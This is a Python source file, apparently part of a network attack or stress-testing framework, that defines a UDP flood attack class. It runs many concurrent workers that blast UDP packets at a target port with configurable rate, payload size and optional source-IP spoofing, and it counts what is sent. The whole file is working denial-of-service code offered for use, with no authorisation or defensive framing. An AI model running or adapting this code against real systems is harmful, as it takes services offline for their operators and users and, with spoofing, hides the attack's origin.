import asyncio
from typing import Any

import structlog

from attack.base import BaseAttacker
from core.rate_controller import GlobalRateController
from utils.packet import PacketCrafter

logger = structlog.get_logger(__name__)


class UDPFloodAttack(BaseAttacker):
    name = "udp_flood"
    description = "UDP flood attack with configurable payload size and optional IP spoofing"

    async def run(
        self,
        target: str = "",
        port: int = 53,
        rate: int = 1000,
        packet_size: int = 512,
        threads: int = 10,
        spoof: bool = False,
        max_packets: int = 0,
        **kwargs: Any,
    ) -> None:
        if not PacketCrafter.PACKET_AVAILABLE:
            logger.error("scapy_required", message="UDP flood requires scapy. Install with: pip install scapy")
            self.session.fail("scapy not available")
            return

        controller = GlobalRateController(rate)

        async def worker() -> None:
            while not self.session.is_stopped:
                await self.session._pause_event.wait()
                await controller.acquire()
                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()
                    return
                self.session.stats.requests_attempted += 1
                sent = PacketCrafter.send_udp_flood(target, port, count=1, payload_size=packet_size, spoof=spoof)
                if sent:
                    self.session.stats.packets_sent += 1
                    self.session.stats.packets_local_sent += 1
                    self.session.stats.bytes_sent += packet_size
                else:
                    self.session.stats.errors += 1
                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()

        tasks = [asyncio.create_task(worker()) for _ in range(threads)]
        self.session._rate_samples = controller.samples

        try:
            await self.session.wait_for_stop()
        finally:
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
